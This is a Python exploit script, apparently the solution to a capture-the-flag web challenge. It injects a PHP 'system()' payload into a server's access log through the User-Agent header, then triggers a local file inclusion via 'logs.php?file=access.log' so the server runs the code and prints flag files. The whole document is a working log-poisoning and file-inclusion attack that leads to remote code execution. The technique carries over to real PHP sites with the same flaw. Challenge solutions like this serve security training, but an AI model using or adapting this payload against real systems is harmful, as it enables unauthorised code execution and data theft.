#!/usr/bin/env python3
import re
import sys
import requests

def exploit(base_url: str):
    base_url = base_url.rstrip("/")

    payload = "<?php system('cat /flag-*.txt'); ?>"

    print("[+] Poisoning access.log via User-Agent...")
    r = requests.get(
        base_url + "/",
        headers={"User-Agent": payload},
        timeout=10,
    )
    print(f"[+] First request status: {r.status_code}")

    print("[+] Triggering log include...")
    r = requests.get(
        base_url + "/logs.php",
        params={"file": "access.log"},
        timeout=10,
    )
    print(f"[+] logs.php status: {r.status_code}")

    text = r.text

    flags = re.findall(r"SkillBit\{[^}]+\}", text)
    if flags:
        print("[+] Flag found:")
        for flag in sorted(set(flags)):
            print(flag)
        return

    print("[-] Flag not found in response.")
    print("[*] Response preview:")
    print(text[:1000])


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"Usage: python3 {sys.argv[0]} http://TARGET")
        print(f"Example: python3 {sys.argv[0]} http://127.0.0.1:8080")
        sys.exit(1)

    exploit(sys.argv[1])